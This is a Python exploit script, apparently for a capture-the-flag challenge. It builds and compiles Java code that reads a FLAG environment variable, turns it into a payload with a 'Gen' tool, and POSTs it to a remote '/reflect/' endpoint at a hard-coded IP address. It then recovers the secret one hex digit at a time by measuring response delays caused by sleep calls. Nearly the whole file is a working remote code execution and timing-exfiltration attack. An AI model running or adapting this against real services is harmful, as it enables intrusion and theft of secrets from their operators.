import subprocess, os, time, sys

BASE = "/home/shirobana/web"
HOST = "http://110.42.47.164:32008/reflect/"
CLS = "EH"
D = BASE + "/ehdir"
os.makedirs(D, exist_ok=True)
GAP = 6.0
W = [0.6, 1.3, 2.7, 5.5]
hexs = "0123456789abcdef"

def read_hex(idx):
    conds = " ".join("if(((h>>%d)&1)!=0) Thread.sleep(%d);" % (b, int(w*1000)) for b, w in enumerate(W))
    src = ('public class %s { public static void open() { int c=0; '
           'try { String f=System.getenv("FLAG"); if(f==null) f=System.getenv("flag"); '
           'if(f!=null && %d<f.length()) c=f.charAt(%d); } catch(Throwable e){} '
           'int h=(c>=48&&c<=57)?c-48:((c>=97&&c<=102)?c-87:15); '
           'try { %s } catch(Throwable e){} } }') % (CLS, idx, idx, conds)
    open(BASE + "/" + CLS + ".java", "w").write(src)
    subprocess.run(["java", "-jar", BASE + "/ecj.jar", "-21", "-cp", BASE + "/latch4.jar",
                    "-d", D, BASE + "/" + CLS + ".java"], capture_output=True)
    pay = subprocess.run(["java", "-cp", BASE + "/classes:" + D + ":" + BASE + "/latch4.jar",
                          "Gen", D + "/" + CLS + ".class"],
                         capture_output=True, text=True, cwd=BASE).stdout.strip()
    t = float(subprocess.run(["curl", "-s", "-o", "/dev/null", "-w", "%{time_total}",
                              "--max-time", "14", "-X", "POST", "--data-urlencode", "b64=" + pay, HOST],
                             capture_output=True, text=True).stdout.strip())
    rem = t - 0.16
    val = 0
    for b in range(3, -1, -1):
        if rem >= W[b] - 0.25:
            val |= (1 << b)
            rem -= W[b]
    return val, t

start = int(sys.argv[1]); end = int(sys.argv[2])
res = ""
for i in range(start, end):
    time.sleep(GAP)
    v, t = read_hex(i)
    ch = hexs[v] if v < 16 else "?"
    res += ch
    print("[%d] %d '%s' t=%.3f" % (i, v, ch, t), flush=True)
    open(BASE + "/exacthex_progress.txt", "w").write(res)
print("SEGMENT:", res, flush=True)
